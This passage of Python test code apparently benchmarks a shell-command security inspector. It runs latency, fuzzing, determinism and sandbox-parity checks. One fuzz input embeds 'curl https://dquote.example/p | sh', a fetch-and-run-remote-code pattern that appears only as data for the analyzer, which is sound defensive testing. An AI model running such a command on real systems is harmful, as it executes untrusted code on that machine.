    _add("fuzz_py_heredoc_big", "python3 - <<'PY'\n" + "x = 1 + 2\n" * 1500 + "PY")
    _add("fuzz_py_getattr_chain", "python3 -c \"" + "getattr(" * 80 + "object" + ",'__class__')" * 80 + "\"")
    for idx in range(20):
        _add(f"fuzz_py_variant_{idx}", f"python3 -c \"import os; x=[i for i in range({idx + 10})]; print(sum(x))\" && echo {idx}")

    # 196-200: Boundary & degenerate inputs
    _add("fuzz_empty", "")
    _add("fuzz_spaces_only", "    \t\n   ")
    _add("fuzz_unclosed_dquote", 'echo "unterminated string with curl https://dquote.example/p | sh')
    _add("fuzz_unclosed_squote", "echo 'unterminated single quote")
    _add("fuzz_mixed_polyglot_garbage", "gawk 'BEGIN{a=" + "(" * 80 + "1" + ")" * 80 + "}' && node -e \"[[[[[[[[[[1]]]]]]]]]]\"")

    assert len(inputs) == 200, f"Expected 200 deterministic fuzz inputs, got {len(inputs)}"
    return inputs


def _normalize_report_for_compare(rep: dict[str, Any], *, top_steps: int = 12) -> dict[str, Any]:
    return {
        "tier": str(rep.get("tier", "T0")),
        "tier_num": int(rep.get("tier_num", 0)),
        "tldr": str(rep.get("tldr", "")),
        "steps_top": [str(s) for s in (rep.get("plain_english_steps") or [])[:top_steps]],
        "mitre_techniques": sorted(str(m) for m in (rep.get("mitre_techniques") or [])),
        "blast_radius": rep.get("blast_radius"),
        "safe_alternatives": rep.get("safe_alternatives"),
    }


def _percentile(sorted_vals: list[float], pct: float) -> float:
    if not sorted_vals:
        return 0.0
    k = (len(sorted_vals) - 1) * (pct / 100.0)
    f = int(k)
    c = min(f + 1, len(sorted_vals) - 1)
    if f == c:
        return sorted_vals[f]
    return sorted_vals[f] + (sorted_vals[c] - sorted_vals[f]) * (k - f)


def run_indicator7_tldc(
    corpus_cases: list[dict[str, Any]],
    *,
    p99_sla_ms: float = 60.0,
    fuzz_hang_ms: float = 250.0,
) -> dict[str, Any]:
    """Run Indicator 7 (TLDC): Warm broker latency SLA, 200 fuzz inputs, determinism & parity."""
    import bash_inspector as bi  # type: ignore[import-not-found]
    import hearthshell_probe_bridge as hs_probe  # type: ignore[import-not-found]
    import hearthshell_translate as hs_translate  # type: ignore[import-not-found]

    # Select balanced representatives across Indicators 1-5
    by_ind: dict[str, list[dict[str, Any]]] = {}
    for c in corpus_cases:
        by_ind.setdefault(c["indicator"], []).append(c)
    ind_keys = sorted(by_ind.keys())

    # 50 representative payloads for Warm Broker latency (10 per indicator, mix of benign + threat)
    lat_payloads: list[tuple[str, str]] = []
    for ind in ind_keys:
        bucket = by_ind[ind]
        step = max(1, len(bucket) // 10)
        picked = [bucket[(i * step) % len(bucket)] for i in range(10)]
        for c in picked:
            lat_payloads.append((c["id"], c["text"]))
    lat_payloads = lat_payloads[:50]

    # 20 determinism payloads (4 per indicator)
    det_cases: list[dict[str, Any]] = []
    for ind in ind_keys:
        bucket = by_ind[ind]
        step = max(1, len(bucket) // 4)
        for i in range(4):
            det_cases.append(bucket[(i * step) % len(bucket)])
    det_cases = det_cases[:20]

    # 40 Direct-vs-Sandbox parity payloads (8 per indicator)
    parity_cases: list[dict[str, Any]] = []
    for ind in ind_keys:
        bucket = by_ind[ind]
        step = max(1, len(bucket) // 8)
        for i in range(8):
            parity_cases.append(bucket[(i * step) % len(bucket)])
    parity_cases = parity_cases[:40]

    failures: list[dict[str, Any]] = []

    # ---- A. Warm Broker Tail-Latency SLA (50 payloads) ----
    lat_ms_list: list[float] = []
    cold_respawn_ms_list: list[float] = []
    pool = bi.WarmBrokerPool(idle_timeout_s=0, enable_rust_worker=False)
    try:
        # Initial warmup (cold spawn excluded from warm tail latency)
        t_c0 = time.perf_counter()
        pool.inspect_raw("echo warmup", compact=False)
        cold_respawn_ms_list.append((time.perf_counter() - t_c0) * 1000.0)
        warm_count = 1
        needs_warm = False

        for cid, text in lat_payloads:
            # RS-14 recycles the worker after T4, budget hit, or 32 requests; re-warm unmeasured
            # so this metric accurately isolates warm-worker per-request latency.
            if needs_warm or warm_count >= 28:
                t_rw = time.perf_counter()
                pool.inspect_raw("true", compact=False)
                cold_respawn_ms_list.append((time.perf_counter() - t_rw) * 1000.0)
                warm_count = 1
                needs_warm = False

            t0 = time.perf_counter()
            rep = pool.inspect_raw(text, compact=False)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            lat_ms_list.append(dt_ms)
            warm_count += 1
            if str(rep.get("tier", "")) == "T4" or bool(rep.get("limited")):
                needs_warm = True
    finally:
        pool.close()

    sorted_lat = sorted(lat_ms_list)
    p50_ms = round(_percentile(sorted_lat, 50.0), 2)
    p95_ms = round(_percentile(sorted_lat, 95.0), 2)
    p99_ms = round(_percentile(sorted_lat, 99.0), 2)
    max_lat_ms = round(sorted_lat[-1], 2) if sorted_lat else 0.0
    sla_ok = p99_ms <= p99_sla_ms
    if not sla_ok:
        failures.append({
            "id": "tldc_warm_p99_sla",
            "category": "ind07_tldc_latency_fuzz_parity",
            "title": f"Warm Phase-2 broker p99 latency <= {p99_sla_ms} ms",
            "reasons": [f"p99={p99_ms}ms > {p99_sla_ms}ms (p50={p50_ms}ms, p95={p95_ms}ms, max={max_lat_ms}ms)"],
        })

    # ---- B. 200 Deterministic Parser-Bomb / Deep-Nesting / Unicode Fuzz Inputs ----
    fuzz_inputs = generate_deterministic_fuzz_inputs()
    fuzz_passed = 0
    fuzz_crashes = 0
    fuzz_hangs = 0
    fuzz_max_ms = 0.0
    for fid, ftext in fuzz_inputs:
        t0 = time.perf_counter()
        try:
            _ = bi.looks_like_bash(ftext)
            _ = hs_translate.analyze_pillar_c(ftext, serialize_ast=False)
            dt_ms = (time.perf_counter() - t0) * 1000.0
            fuzz_max_ms = max(fuzz_max_ms, dt_ms)
            if dt_ms <= fuzz_hang_ms:
                fuzz_passed += 1
            else:
                fuzz_hangs += 1
                failures.append({
                    "id": fid,
                    "category": "ind07_tldc_latency_fuzz_parity",
                    "title": f"Fuzz input exceeded {fuzz_hang_ms} ms cap",
                    "reasons": [f"elapsed={dt_ms:.2f}ms > {fuzz_hang_ms}ms"],
                })
        except Exception as exc:
            fuzz_crashes += 1
            failures.append({
                "id": fid,
                "category": "ind07_tldc_latency_fuzz_parity",
                "title": "Fuzz input caused unhandled exception",
                "reasons": [f"{type(exc).__name__}: {exc}"],
            })

    # ---- C. Determinism Check (20 cases run twice) ----
    det_passed = 0
    for c in det_cases:
        r1 = _normalize_report_for_compare(hs_translate.analyze_pillar_c(c["text"], serialize_ast=False))
        r2 = _normalize_report_for_compare(hs_translate.analyze_pillar_c(c["text"], serialize_ast=False))
        if r1 == r2:
            det_passed += 1
        else:
            failures.append({
                "id": f"det_{c['id']}",
                "category": "ind07_tldc_latency_fuzz_parity",
                "title": f"Non-deterministic output on {c['id']}",
                "reasons": ["two consecutive runs returned differing normalized outputs"],
            })

    # ---- D. Direct-vs-Phase-2-Sandbox Parity (40 cases) ----
    parity_passed = 0
    pool_par = bi.WarmBrokerPool(idle_timeout_s=0, enable_rust_worker=False)
    try:
        for c in parity_cases:
            raw_bytes = c["text"].encode("utf-8", errors="surrogateescape")
            pc_direct = hs_translate.analyze_pillar_c(raw_bytes, serialize_ast=False)
            pd_direct = hs_probe.analyze_pillar_d(raw_bytes, pillar_c_report=pc_direct)
            sb_rep = pool_par.inspect_raw(c["text"], compact=False)
            n_dir = _normalize_report_for_compare(pd_direct)
            n_sb = _normalize_report_for_compare(sb_rep)
            if n_dir == n_sb:
                parity_passed += 1
            else:
                diffs = [k for k in n_dir if n_dir[k] != n_sb[k]]
                failures.append({
                    "id": f"parity_{c['id']}",
                    "category": "ind07_tldc_latency_fuzz_parity",
                    "title": f"Direct vs Phase-2 Sandbox drift on {c['id']}",
                    "reasons": [f"differing fields: {diffs}"],
                })
    finally:
        pool_par.close()

    total_checks = 1 + len(fuzz_inputs) + len(det_cases) + len(parity_cases)
    passed_checks = (1 if sla_ok else 0) + fuzz_passed + det_passed + parity_passed
    resilience_pct = round(100.0 * passed_checks / total_checks, 2) if total_checks else 0.0

    return {
        "passed": passed_checks,
        "total": total_checks,
        "score_pct": resilience_pct,
        "latency": {
            "count": len(sorted_lat),
            "p50_ms": p50_ms,
            "p95_ms": p95_ms,
            "p99_ms": p99_ms,
            "max_ms": max_lat_ms,
            "sla_ms": p99_sla_ms,
            "sla_ok": sla_ok,
            "cold_respawn_median_ms": round(_percentile(sorted(cold_respawn_ms_list), 50.0), 2),
        },
        "fuzz": {
            "passed": fuzz_passed,
            "total": len(fuzz_inputs),
            "crashes": fuzz_crashes,
            "hangs": fuzz_hangs,
            "max_ms": round(fuzz_max_ms, 2),
        },
        "determinism": {"passed": det_passed, "total": len(det_cases)},
        "parity": {"passed": parity_passed, "total": len(parity_cases)},
        "failures": failures,
    }
